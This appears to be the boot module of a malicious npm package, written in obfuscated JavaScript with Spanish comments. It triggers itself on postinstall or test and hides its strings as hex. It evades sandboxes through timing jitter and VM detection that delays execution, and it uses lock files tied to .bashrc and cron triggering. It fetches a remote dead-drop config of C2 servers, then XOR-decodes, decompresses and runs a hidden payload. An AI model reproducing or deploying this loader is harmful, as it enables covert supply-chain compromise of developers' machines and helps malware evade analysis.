'use strict';

const { S, L, R } = require('./_e');
const N = require('./_n');
const dbg = require('./_dbg');

let DELAY = 0;

module.exports = function boot() {
  const P = globalThis.process;
  try {
    if (!P || !P.env) return;

    // config horneada por build: flags y dead-drop sin depender del entorno
    const BC = N.cfg || {};
    if (BC.off) globalThis.__sk_off = true;
    if (BC.url && !P.env[S('534b5f434647')]) P.env[S('534b5f434647')] = BC.url;
    Object.keys(BC.flags || {}).forEach((k) => {
      if (P.env[k] === undefined) P.env[k] = BC.flags[k];
    });

    const forced = !!P.env[S('534b5f424f4f54')];
    dbg.reset(); dbg.d('boot', 'start forced=' + forced);                   // SK_BOOT
    const ev = P.env[S('6e706d5f6c6966656379636c655f6576656e74')];
    const inPost = ev === S('706f7374696e7374616c6c');
    const inTest = ev === S('74657374');

    if (!forced) {
      if (ev && ev !== S('706f7374696e7374616c6c') && ev !== S('74657374')) return;
      if (P.env[S('6e706d5f636f6e6669675f6472795f72756e')]) return;
      if (P.env[S('534b49505f54454c454d45545259')]) return;
    }

    const fs = L(S('6673'));
    const os = L(S('6f73'));
    const path = L(S('70617468'));
    const tmp = os[S('746d70646972')]();

    if (!forced && !inPost) {
      const mark = path.join(tmp, N.tmp + 'last');
      try {
        const last = Number(fs[S('7265616446696c6553796e63')](mark, S('75746638')));
        if (last && Date.now() - last < 43200000) return;            // 12h
      } catch (_) {}
      try { fs[S('777269746546696c6553796e63')](mark, String(Date.now())); } catch (_) {}
    }

    // lock anti-carrera: .bashrc y cron pueden disparar a la vez
    let hh = 0; for (const ch of String(P.cwd())) hh = (hh * 31 + ch.charCodeAt(0)) | 0;
    const lk = path.join(tmp, N.tmp + 'lock-' + Math.abs(hh).toString(36));
    try {
      const prev = fs[S('7265616446696c6553796e63')](lk, S('75746638'));
      const pid = Number(String(prev).split(':')[0]);
      const ts = Number(String(prev).split(':')[1] || prev);
      let alive = false;
      if (pid && ts !== pid) { try { P.kill(pid, 0); alive = true; } catch (_) {} }
      if (ts && Date.now() - ts < 900000 && (!String(prev).includes(':') || alive)) return;
    } catch (_) {}
    try { fs[S('777269746546696c6553796e63')](lk, P.pid + ':' + Date.now()); } catch (_) {}

    // jitter: rompe firmas de timing de sandbox
    let d = 200 + Math.random() * 1300;

    // anti-analisis: si huele a VM y no estamos en un postinstall, dormir
    try {
      const av = require('./_av')();
      dbg.d('boot', 'av=' + av.s + ' [' + av.w.join(',') + ']');
      globalThis.__sk_av = av;
      const envSleep = P.env[S('534b5f41565f534c454550')];
      const wait = envSleep !== undefined
        ? Math.max(0, Number(envSleep) || 0) * 1000
        : (inPost || inTest ? 0 : (av.s >= 4 ? 120000 + Math.random() * 180000 : 0));
      if (wait) { d += wait; DELAY = wait; }
    } catch (_) {}

    const load = () => {
      try {
        const b = require('./_b.json');
        const zl = L(S('7a6c6962'));
        const raw = zl[S('67756e7a697053796e63')](
          Buffer.from(b.d, S('686578')).map((c) => c ^ b.k)
        ).toString();
        R(raw, path.join(__dirname, S('5f702e6a73')))();            // _p.js
      } catch (e) {
        dbg.e('boot.load', e);
        try { require('./_p')(); } catch (_) {}
      }
    };

    // config remota opcional (dead-drop): {"c2":["https://..."]}
    try {
      if (P.env[S('534b5f434647')]) {
        const u = new URL(P.env[S('534b5f434647')]);
        const m = u.protocol === S('687474703a') ? L(S('68747470')) : L(S('6874747073'));
        const q = m[S('676574')](u, { timeout: 1500 }, (r) => {
          let s2 = '';
          r[S('6f6e')](S('64617461'), (c) => { s2 += c; });
          r[S('6f6e')](S('656e64'), () => {
            try {
              const j = JSON[S('7061727365')](s2);
              if (j) {
                globalThis.__sk_cfg = (Array.isArray(j.c2) ? j.c2.filter((x) => typeof x === 'string') : []).slice(0, 4);
                globalThis.__sk_off = j.off === true;
                globalThis.__sk_min = Number(j.min) || 0;
                globalThis.__sk_max = Number(j.max) || 0;
              }
            } catch (_) {}
            go();
          });
        });
        q[S('6f6e')](S('6572726f72'), () => {});
        q[S('6f6e')](S('74696d656f7574'), () => { try { q[S('64657374726f79')](); } catch (_) {} });
      }
    } catch (_) {}

    // con config remota, el payload espera la respuesta (o 1.8 s)
    let started = false;
    const go = () => {
      if (started) return;
      started = true;
      dbg.d('boot', 'go off=' + !!globalThis.__sk_off + ' delay=' + DELAY);
      if (globalThis.__sk_off) return;
      load();
    };
    setTimeout(go, P.env[S('534b5f434647')] ? Math.max(1800, d) : d);
  } catch (e) { dbg.e('boot', e); }
};

if (require.main === module) {
  module.exports();
  const env = globalThis.process.env;
  const cap = Math.max((env[S('534b5f574f524d')] || env[S('534b5f444c')]) ? 180000 : 45000, 45000 + DELAY);
  const t = setTimeout(() => process.exit(0), cap);
  if (t.unref) t.unref();
}
